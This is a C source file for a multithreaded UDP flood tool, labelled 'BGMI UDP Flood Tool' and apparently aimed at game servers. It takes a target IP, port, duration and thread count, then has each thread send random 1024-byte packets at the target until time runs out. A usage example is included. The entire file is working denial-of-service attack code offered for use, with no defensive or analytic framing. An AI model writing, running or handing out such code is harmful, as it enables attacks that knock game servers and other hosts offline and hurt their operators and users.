#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <pthread.h>
#include <time.h>
#include <errno.h>

// Simplified configuration
#define PACKET_SIZE 1024      // Optimal for gaming packets
#define THREAD_DELAY 100000   // 100ms between sends (microseconds)
#define MAX_THREADS 200       // Maximum allowed threads

// Global configuration
typedef struct {
    char *target_ip;
    int target_port;
    time_t end_time;
} attack_config;

// Simple UDP flood function
void *udp_flood(void *arg) {
    attack_config *config = (attack_config *)arg;
    
    // Create socket
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) {
        perror("Socket creation failed");
        return NULL;
    }
    
    // Configure server address
    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(config->target_port);
    inet_pton(AF_INET, config->target_ip, &server_addr.sin_addr);
    
    // Prepare payload (random content)
    unsigned char payload[PACKET_SIZE];
    for (int i = 0; i < PACKET_SIZE; i++) {
        payload[i] = rand() % 256;
    }
    
    printf("Thread started for %s:%d\n", config->target_ip, config->target_port);
    
    // Attack loop
    while (time(NULL) < config->end_time) {
        sendto(sock, payload, PACKET_SIZE, 0,
              (struct sockaddr *)&server_addr, sizeof(server_addr));
        
        // Regulate sending speed
        usleep(THREAD_DELAY);
    }
    
    close(sock);
    printf("Thread finished\n");
    return NULL;
}

int main(int argc, char *argv[]) {
    printf("BGMI UDP Flood Tool\n");
    printf("-------------------\n");
    
    if (argc != 5) {
        printf("Usage: %s <IP> <PORT> <DURATION> <THREADS>\n", argv[0]);
        printf("Example: %s 127.0.0.1 19132 60 20\n", argv[0]);
        return 1;
    }
    
    // Parse arguments
    char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int thread_count = atoi(argv[4]);
    
    // Validate input
    if (thread_count <= 0 || thread_count > MAX_THREADS) {
        printf("Invalid thread count. Use 1-%d\n", MAX_THREADS);
        return 1;
    }
    
    if (duration <= 0) {
        printf("Duration must be positive\n");
        return 1;
    }
    
    // Create shared config
    attack_config config;
    config.target_ip = ip;
    config.target_port = port;
    config.end_time = time(NULL) + duration;
    
    printf("Starting attack on %s:%d for %d seconds with %d threads\n", 
           ip, port, duration, thread_count);
    
    pthread_t threads[MAX_THREADS];
    int threads_created = 0;
    
    // Create threads
    for (int i = 0; i < thread_count; i++) {
        if (pthread_create(&threads[i], NULL, udp_flood, &config) == 0) {
            threads_created++;
            // Space out thread creation
            usleep(10000); // 10ms
        } else {
            perror("Thread creation failed");
        }
    }
    
    printf("Created %d threads. Attack running...\n", threads_created);
    
    // Wait for attack duration
    sleep(duration);
    
    printf("Attack finished\n");
    return 0;
}